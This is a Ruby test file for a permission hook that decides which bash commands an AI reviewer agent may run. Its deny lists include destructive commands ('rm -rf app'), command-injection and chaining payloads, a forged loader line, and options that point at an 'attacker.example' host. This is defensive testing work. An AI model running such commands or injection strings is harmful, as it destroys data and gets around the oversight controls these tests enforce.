# frozen_string_literal: true

require "test_helper"
require "open3"

class RestrictReviewerExecuteTest < ActiveSupport::TestCase
  SCRIPT = Rails.root.join(".github/hooks/scripts/restrict-reviewer-execute.sh").to_s
  LOADER_LINE = ". #{File.join(File.dirname(SCRIPT), 'devenv-agent-env.sh')}"

  test "denies commands that chain, substitute, redirect, or expand" do
    [
      "rm -rf app",
      "git status\nrm -rf app",
      "git log $(rm -rf app)",
      "git log `rm -rf app`",
      "git status > x",
      "git diff < x",
      "git status & rm -rf app",
      "git status && rm -rf app",
      "git status | sh",
      "git status; rm -rf app",
      "git branch {-D,main}",
      "git diff {--output=pwned,@{0}}",
      "git diff *",
      "git log --o*",
      "git status ?",
      "git ls-files [-]-output=x",
      "git log (x)",
      "git branch origin/main HEAD # -v",
      "git status \u0000; rm -rf app",
      "PAGER=x git log"
    ].each { |command| assert_decision "deny", command }
  end

  test "denies a forged loader line in front of a denied command" do
    assert_decision "deny", ". /dev/null; rm -rf app; . '#{File.dirname(SCRIPT)}/devenv-agent-env.sh'\ngit status"
  end

  test "strips the relative loader line only when cwd is the repo root" do
    command = ". .github/hooks/scripts/devenv-agent-env.sh\ngit status"

    assert_decision "allow", command, cwd: Rails.root.to_s
    Dir.mktmpdir { |other| assert_decision "deny", command, cwd: other }
    assert_decision "deny", command
  end

  test "denies mutating forms of allowed commands" do
    [
      "git branch -D main",
      "git branch -dr origin/main",
      "git branch --delete main",
      "git branch -m main other",
      "git branch new-branch",
      "git diff --output=file",
      "git log --outp=file",
      "git show --output file",
      "gh pr view -R attacker.example/o/r 1",
      "gh pr view --repo=attacker.example/o/r 1",
      "gh issue view https://attacker.example/o/r/issues/1",
      "pnpm list --parseable --pnpmfile=/tmp/x.cjs",
      "pnpm list --parseable -C /tmp",
      "pnpm list --parseable --depth /tmp",
      "git fetch --upload-pack=touch origin",
      "git fetch --upl=touch origin",
      "git fetch origin main:main",
      "git fetch origin +main",
      "git fetch https://attacker.example/o/r",
      "git fetch upstream main",
      "git fetch",
      "git fetch -q",
      "git fetch --prune origin",
      "git range-diff --output=file origin/main a b",
      "git reset --hard origin/main",
      "git push --force-with-lease",
      "git rebase origin/main"
    ].each { |command| assert_decision "deny", command }
  end

  test "allows single read-only inspection commands" do
    [
      "git status",
      "git log --oneline -5",
      "git diff main...HEAD -- app",
      "git show HEAD@{1}",
      "git blame app/models/sample.rb",
      "git branch -a",
      "git branch --contains HEAD",
      "git branch --list 'agents/*'",
      "git log -- \"*.rb\" app/\\*.rb",
      "git rev-parse HEAD",
      "bundle show rails",
      "pnpm list @hotwired/stimulus --parseable",
      "pnpm list --parseable --depth 0 --prod",
      "gh pr view 123",
      "gh issue view 456",
      "AI_AGENT=1 devenv shell -- bundle show rails",
      "git fetch origin",
      "git fetch -q origin agents/feature-x",
      "git fetch --no-tags origin pull/123/head",
      "git diff origin/main...FETCH_HEAD",
      "git rev-parse FETCH_HEAD",
      "git merge-base --is-ancestor HEAD origin/agents/feature-x",
      "git cherry origin/agents/feature-x HEAD",
      "git range-diff origin/main origin/feature-x@{1} origin/feature-x",
      "git status -sb",
      "#{LOADER_LINE}\ngit status"
    ].each { |command| assert_decision "allow", command }
  end

  test "allows security scanners only for the security reviewer, in their documented forms" do
    scanners = [
      "bin/brakeman --quiet --no-pager --exit-on-warn --exit-on-error",
      "bin/bundler-audit check",
      "pnpm audit"
    ]
    scanners.each { |command| assert_decision "deny", command }
    (scanners + [ "bin/bundler-audit", "pnpm audit --prod --audit-level critical" ]).each do |command|
      assert_decision "allow", command, security_audit: true
    end

    [
      "bin/brakeman -o report.html",
      "bin/brakeman --out=report.html",
      "bin/brakeman -I",
      "bin/brakeman --create-config=.git/HEAD",
      "bin/brakeman -C.git/config",
      "bin/brakeman --add-checks-path=tmp --allow-check-paths-in-config",
      "bin/bundler-audit update",
      "bin/bundler-audit check --update",
      "bin/bundler-audit check -u",
      "bin/bundler-audit check --database=/tmp/advisory-db",
      "pnpm audit --fix",
      "pnpm audit --registry=https://attacker.example/x/",
      "pnpm audit --audit-level https://attacker.example"
    ].each { |command| assert_decision "deny", command, security_audit: true }
  end

  test "ignores non-bash tool calls" do
    output, = Open3.capture2(SCRIPT, stdin_data: { toolName: "view", toolArgs: { path: "app" } }.to_json)

    assert_equal({}, JSON.parse(output))
  end

  private

  def assert_decision(expected, command, security_audit: false, cwd: nil)
    env = security_audit ? { "ALLOW_SECURITY_AUDIT" => "1" } : {}
    event = { toolName: "bash", toolArgs: { command: } }
    event[:cwd] = cwd if cwd
    output, = Open3.capture2(env, SCRIPT, stdin_data: event.to_json)

    assert_equal expected, JSON.parse(output)["permissionDecision"], "Expected #{expected} for #{command.inspect}"
  end
end
